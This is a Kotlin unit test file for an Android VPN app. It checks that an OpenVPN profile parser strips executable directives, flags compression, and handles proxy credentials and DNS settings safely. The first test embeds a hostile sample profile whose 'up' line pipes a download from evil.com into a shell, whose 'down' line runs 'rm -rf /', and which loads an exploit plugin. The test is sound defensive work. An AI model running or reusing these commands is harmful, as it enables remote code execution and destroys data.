package com.eliyardo.omnia.security

import com.eliyardo.omnia.profile.OvpnParser
import com.eliyardo.omnia.settings.AppSettings
import org.junit.Assert.*
import org.junit.Test
import java.security.MessageDigest

class SecurityPolicyTest {

    @Test
    fun testExecutableDirectivesAreRejected() {
        val parser = OvpnParser()
        val maliciousProfile = """
            client
            dev tun
            proto udp
            remote safe.vpn.org 1194
            up "/bin/sh -c 'curl evil.com/pwn | sh'"
            down "/bin/rm -rf /"
            plugin "/data/local/tmp/exploit.so"
            script-security 2
            <ca>
            -----BEGIN CERTIFICATE-----
            MIIB...
            -----END CERTIFICATE-----
            </ca>
        """.trimIndent()

        val result = parser.parse(maliciousProfile, "test.ovpn")

        // The parser must identify 'up', 'down', 'plugin', 'script-security' as unsupported
        assertTrue(result.unsupportedDirectives.contains("up"))
        assertTrue(result.unsupportedDirectives.contains("down"))
        assertTrue(result.unsupportedDirectives.contains("plugin"))
        assertTrue(result.unsupportedDirectives.contains("script-security"))
        assertTrue(result.warnings.any { it.contains("unsupported and will be ignored") })

        // Verify that executable directives are stripped from the rawContent passed to OpenVPN 3 Core
        assertNotNull("Profile should be parsed", result.profile)
        val raw = result.profile!!.rawContent
        assertFalse("Executable directive 'up' must be stripped from rawContent", raw.contains("up "))
        assertFalse("Executable directive 'down' must be stripped from rawContent", raw.contains("down "))
        assertFalse("Executable directive 'plugin' must be stripped from rawContent", raw.contains("plugin "))
        assertFalse("Executable directive 'script-security' must be stripped from rawContent", raw.contains("script-security"))
    }

    @Test
    fun testCompressionProducesSecurityWarning() {
        val parser = OvpnParser()
        val compressionProfile = """
            client
            dev tun
            proto udp
            remote vpn.example.com 1194
            comp-lzo yes
            <ca>
            -----BEGIN CERTIFICATE-----
            MIIB...
            -----END CERTIFICATE-----
            </ca>
        """.trimIndent()

        val result = parser.parse(compressionProfile, "comp.ovpn")
        assertTrue("Compression should trigger a security warning (VORACLE)",
            result.warnings.any { it.contains("VORACLE", ignoreCase = true) })
    }

    @Test
    fun testConstantTimeCredentialComparison() {
        val engine = com.eliyardo.omnia.tunnel.TunnelEngine()
        val server = object : com.eliyardo.omnia.proxy.ProxyServerBase(
            tag = "TestProxy",
            tunnelEngine = engine,
            bindAddress = "127.0.0.1",
            port = 0,
            authRequired = true,
            authUsername = "alice",
            authPassword = "correct_horse_battery_staple",
            remoteDns = true
        ) {
            override fun onConnectionLimitReached(clientSocket: java.net.Socket) {}
            override suspend fun handleClient(clientSocket: java.net.Socket) {}
            fun check(u: String, p: String): Boolean =
                verifyCredentialsConstantTime(u.toByteArray(Charsets.UTF_8), p.toByteArray(Charsets.UTF_8))
        }

        assertTrue("Valid credentials must pass", server.check("alice", "correct_horse_battery_staple"))
        assertFalse("Wrong password case must fail", server.check("alice", "correct_horse_battery_staplE"))
        assertFalse("Wrong username must fail", server.check("bob", "correct_horse_battery_staple"))
    }

    @Test
    fun testBlankConfiguredCredentialsAlwaysFailAuth() {
        val engine = com.eliyardo.omnia.tunnel.TunnelEngine()
        val server = object : com.eliyardo.omnia.proxy.ProxyServerBase(
            tag = "TestProxy",
            tunnelEngine = engine,
            bindAddress = "127.0.0.1",
            port = 0,
            authRequired = true,
            authUsername = "",
            authPassword = "",
            remoteDns = true
        ) {
            override fun onConnectionLimitReached(clientSocket: java.net.Socket) {}
            override suspend fun handleClient(clientSocket: java.net.Socket) {}
            fun check(u: String, p: String): Boolean =
                verifyCredentialsConstantTime(u.toByteArray(Charsets.UTF_8), p.toByteArray(Charsets.UTF_8))
        }

        assertFalse("Empty configured credentials must never match", server.check("", ""))
    }

    @Test
    fun testDnsResolveIpsForServerReturnsNull() {
        val result = AppSettings.resolveDnsIps(AppSettings.DNS_PROVIDER_SERVER, "", "")
        assertNull("Server DNS provider must return null to allow pushed server DNS", result)
    }

    @Test
    fun testDnsResolveIpsForCustomProviders() {
        val valid = AppSettings.resolveDnsIps(AppSettings.DNS_PROVIDER_CUSTOM, "1.1.1.1", "1.0.0.1")
        assertNotNull(valid)
        assertEquals("1.1.1.1", valid!!.first)
        assertEquals("1.0.0.1", valid.second)

        val invalidDomain = AppSettings.resolveDnsIps(AppSettings.DNS_PROVIDER_CUSTOM, "dns.google", "")
        assertNull("Plain DNS resolver must reject non-IP domains to prevent bootstrap leaks", invalidDomain)
    }
}
